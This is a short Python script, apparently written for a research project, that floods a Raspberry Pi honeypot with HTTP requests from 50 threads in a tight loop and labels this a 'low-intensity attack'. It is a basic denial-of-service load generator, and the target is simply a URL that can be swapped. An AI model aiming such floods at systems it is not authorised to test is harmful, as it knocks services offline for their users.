import threading
import requests
import time

# Use the IP address of your Raspberry Pi
TARGET_URL = "http://raspberrypi.local/"

def attack():
    while True:
        try:
            # Send the request to the honeypot
            requests.get(TARGET_URL, timeout=1)
            print("Request sent to Honeypot...")
            
            # This delay makes the attack 'Low Intensity' for research paper
            time.sleep(0.02) 
            
        except:
            # Handles connection drops if the Pi is overwhelmed
            pass

# Start 50 'attackers' at once
print("🚀 Starting Low-Intensity Attack for Research Data...")
for i in range(50):
    thread = threading.Thread(target=attack)
    thread.daemon = True
    thread.start()

# Keeping the script running until you press Ctrl+C
while True:
    time.sleep(1)
